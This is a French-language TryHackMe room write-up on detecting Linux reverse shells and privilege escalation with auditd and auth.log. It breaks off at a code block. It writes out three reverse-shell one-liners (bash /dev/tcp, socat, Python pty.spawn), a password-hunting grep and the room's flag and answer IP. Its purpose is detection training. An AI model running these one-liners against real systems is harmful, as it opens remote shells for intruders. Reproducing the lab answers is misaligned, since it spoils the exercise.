# Linux Threat Detection 3 — Linux Security Monitoring (TryHackMe)

**Catégorie :** Blue Team / SOC / Linux Security Monitoring  
**Date de complétion :** 10/12/2026  
**Lien :** https://tryhackme.com/room/linuxthreatdetection3  
**Parcours :** [SOC Level 1](https://tryhackme.com/path/outline/soclevel1)

---

## 🎯 Objectif de la room

Dernier volet de la trilogie *Linux Threat Detection*, cette room couvre les **phases finales** d'une intrusion sur Linux : l'établissement d'un **reverse shell** pour contourner les limitations d'un web shell, l'**élévation de privilèges** vers `root`, et les **mécanismes de persistance** (service `systemd`, tâche `cron`, compte backdoor, clé SSH). L'objectif est de savoir **reconstruire une chaîne d'attaque complète** à partir des journaux `auditd` et `auth.log`, en remontant l'arbre de processus pour prouver l'origine de chaque action.

---

## 🧠 Ce que j'ai appris

### Reverse shells : quand le web shell ne suffit plus

Un accès initial via une **injection de commandes** (comme dans l'application `TryPingMe`) offre un canal limité : pas de `Ctrl+C`, timeouts, sortie tronquée, restrictions réseau. Pour obtenir un **terminal interactif complet**, l'attaquant établit un **reverse shell** — une connexion **sortante** de la victime vers l'attaquant.

**Trois méthodes courantes sur Linux :**

| Commande (côté victime) | Mécanisme |
|---|---|
| `bash -i >& /dev/tcp/10.10.10.10/1337 0>&1` | Connexion TCP directe vers l'attaquant, puis lancement de `bash` |
| `socat TCP:10.20.20.20:2525 EXEC:'bash',pty,stderr,setsid,sigint,sane` | `socat` fournit un **pseudo-terminal (pty)** complet |
| `python3 -c '... s.connect(("10.30.30.30",80)); pty.spawn("bash")'` | Alternative Python avec `pty.spawn` |

**Détection avec `auditd`** : les reverse shells sont considérés comme des **alertes critiques** car ils indiquent qu'un **attaquant humain** est actif sur la machine. La démarche est toujours la même :

1. `ausearch -i -x socat` → identifier l'exécution suspecte (`proctitle`, `pid`, `ppid`).
2. `ausearch -i --pid <ppid>` → remonter au **processus parent**.
3. Répéter jusqu'à atteindre le **service d'origine** (ex. `/usr/bin/python3 /opt/trypingme/main.py`).
4. `ausearch -i --ppid <pid_du_reverse_shell> | grep proctitle` → lister **toutes les commandes** exécutées depuis le shell (Discovery, etc.).

**Résultats du scénario** : l'utilisateur du service web est **`svctrypingme`** ; le flag renvoyé par la simulation de reverse shell est **`THM{revshells_practitioner!}`** ; et l'IP ayant réellement spawné un reverse shell via `TryPingMe` est **`10.14.105.255`**.

### Élévation de privilèges : de `svctrypingme` à `root`

Une fois le shell obtenu, l'attaquant cherche à **devenir `root`**. La room illustre une voie classique : la découverte d'un fichier de configuration contenant des secrets.

**Commandes de découverte** : l'attaquant cherche le mot-clé `pass` dans les fichiers :
```bash
grep -iR pass .